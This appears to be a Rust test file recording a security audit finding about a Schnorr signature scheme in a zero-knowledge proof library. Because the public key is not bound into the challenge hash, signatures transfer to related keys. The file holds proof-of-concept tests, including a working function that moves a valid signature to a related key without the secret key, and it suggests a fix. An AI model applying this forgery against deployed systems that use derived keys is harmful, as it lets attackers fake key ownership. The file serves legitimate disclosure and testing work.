//! # Finding H3 (Low): the Schnorr challenge doesn't bind the public key (related-key transfer)
//!
//! ## Where
//!
//! `src/backends/plonky2/primitives/ec/schnorr.rs`:
//! - native `Signature::verify` / `SecretKey::sign` (~L57, ~L245) compute
//!   `e = H(R.u ‖ msg)` with `hash(msg, r)` (~L344);
//! - in-circuit `SignatureTarget::verify` (~L210) hashes `r.u ‖ msg` only.
//!
//! The public key is not an input of the challenge hash.
//!
//! ## Mechanism
//!
//! Verification computes `R = s·G + e·pk` and checks `e == H(R.u ‖ msg)`. Take a valid signature
//! `(s, e)` on `msg` under `pk`, and any public `δ`. Let `pk' = pk + δ·G` and
//! `s' = s − e·δ mod n`. Then `s'·G + e·pk' = s·G + e·pk = R`, so `(s', e)` is a valid signature
//! on `msg` under `pk'`. Nobody had to sign anything with `pk'`: whoever does the conversion
//! doesn't know `sk' = sk − δ` (keys are `pk = −sk·G`).
//!
//! The MainPod circuit then proves `SignedBy(msg, pk')` for it.
//!
//! The invariant in `pod2.md` ("SignedBy msg pk iff verify_sig(msg, pk, sig)") still holds to the
//! letter, because `verify_sig` accepts. What breaks is the usual reading of SignedBy, which is
//! also the one in DO's podlang reference: "`message` is signed by the holder of `pubkey`".
//! A signature by the holder of `pk` yields `SignedBy(msg, pk')` for infinitely many keys `pk'`
//! that nobody chose to sign with. This is the "duplicate-signature key selection" /
//! related-key weakness of Schnorr without key prefixing.
//!
//! It is exploitable when an application:
//! - derives keys additively with a public tweak (BIP32-style non-hardened derivation,
//!   `pk_child = pk_parent + t·G`): a signature by the parent becomes a signature by every child,
//!   and vice versa; or
//! - lets someone register a key without proof of possession: an attacker registers
//!   `pk' = pk_victim + δ·G` and then "signs", under `pk'`, every message the victim ever signed.
//!
//! A related edge case: the identity point is a valid public key (`sk = 0` passes
//! `sk ≤ n − 1` in the circuit and `sk < n` natively), so `SignedBy(m, pk_identity)` is provable
//! for every `m`. That's consistent with the spec (sk = 0 is public), but consumers mustn't use
//! `pk_identity = Poseidon(0^10)` as a "no owner" sentinel.
//!
//! ## Does it affect DO?
//!
//! Not today: no txlib predicate, SDK host method or podlang file in DO uses `SignedBy` or
//! `PublicKey` (`libs/sdk/src/lib.rs` ~L1898 omits them on purpose). It matters only if a future
//! class plugin uses `SignedBy` for ownership with derived keys, or without proof of possession.
//! `331a1145` has the same code (the ec/schnorr files are unchanged between the pin and HEAD).
//!
//! ## Suggested fix
//!
//! Hash the public key into the challenge: `e = H(R.u ‖ pk.x ‖ pk.u ‖ msg)` (or
//! `H(R.u ‖ Poseidon(pk) ‖ msg)`), natively and in `SignatureTarget::verify`. This changes the
//! signature format and the MainPod circuit, so the vd set must be regenerated. Otherwise,
//! document that SignedBy gives no guarantee against related keys.

use num::BigUint;
use num_bigint::RandBigInt;
use plonky2::{
    iop::witness::PartialWitness,
    plonk::{circuit_builder::CircuitBuilder, circuit_data::CircuitConfig},
};
use rand::rngs::OsRng;

use crate::{
    backends::plonky2::{
        basetypes::{C, D},
        primitives::{
            ec::{
                curve::{Point, GROUP_ORDER},
                schnorr::{SecretKey, Signature},
            },
            signature::{verify_signature_circuit, SignatureVerifyTarget},
        },
    },
    middleware::{Operation, Params, RawValue, Statement, Value, F},
};

/// Converts a signature under `pk` into one under `pk + delta·G`, without the secret key.
fn transfer(sig: &Signature, delta: &BigUint) -> Signature {
    let n = &*GROUP_ORDER;
    let e_delta = (&sig.e * delta) % n;
    let s = (&sig.s % n + n - e_delta) % n;
    Signature {
        s,
        e: sig.e.clone(),
    }
}

/// PoC: a signature by `sk` on `msg` becomes a valid signature on `msg` under
/// `pk' = pk + δ·G`, accepted by the native check and by the in-circuit verifier.
#[test]
fn poc_signature_transfers_to_related_key() -> anyhow::Result<()> {
    // The victim signs a message with its key.
    let sk = SecretKey::new_rand();
    let pk = sk.public_key();
    let msg = RawValue::from(42);
    let sig = sk.sign(msg, &OsRng.gen_biguint_below(&GROUP_ORDER));
    assert!(sig.verify(pk, msg));

    // The attacker picks δ and derives pk' and sig' from public data only.
    let delta = OsRng.gen_biguint_below(&GROUP_ORDER);
    let pk_related = pk + &delta * Point::generator();
    assert_ne!(pk_related, pk);
    assert!(pk_related.is_in_subgroup());
    let sig_related = transfer(&sig, &delta);

    // Native: Signature::verify and Operation::check accept SignedBy(msg, pk').
    assert!(sig_related.verify(pk_related, msg));
    let op = Operation::SignedByFromEntries(Statement::None, Statement::None, sig_related.clone());
    let st = Statement::SignedBy(Value::from(msg).into(), Value::from(pk_related).into());
    assert!(op.check(&Params::default(), &st)?);

    // Circuit: the signature gadget used by the MainPod aux table proves it.
    let mut builder = CircuitBuilder::<F, D>::new(CircuitConfig::standard_recursion_config());
    let targets = SignatureVerifyTarget::new_virtual(&mut builder);
    verify_signature_circuit(&mut builder, &targets);
    let mut pw = PartialWitness::<F>::new();
    targets.set_targets(&mut pw, true, pk_related, msg, sig_related)?;
    let data = builder.build::<C>();
    let proof = data.prove(pw)?;
    data.verify(proof)?;
    Ok(())
}

/// Edge case: the identity point is a valid public key (sk = 0), so SignedBy(m, identity) holds
/// for every m. Consistent with the spec, but `pk_identity` must not be used as a sentinel.
#[test]
fn poc_identity_public_key_is_accepted() -> anyhow::Result<()> {
    let sk0 = SecretKey(BigUint::ZERO);
    let identity = sk0.public_key();
    assert!(identity.is_zero());
    assert!(identity.is_in_subgroup());

    let params = Params::default();
    let st = Statement::PublicKey(Value::from(sk0.clone()).into(), Value::from(identity).into());
    assert!(Operation::PublicKeyFromEntries(Statement::None, Statement::None).check(&params, &st)?);

    // Anyone can produce a signature for any message under the identity key.
    let msg = RawValue::from(7);
    let sig = sk0.sign(msg, &BigUint::from(5u32));
    let st = Statement::SignedBy(Value::from(msg).into(), Value::from(identity).into());
    assert!(Operation::SignedByFromEntries(Statement::None, Statement::None, sig).check(&params, &st)?);
    Ok(())
}
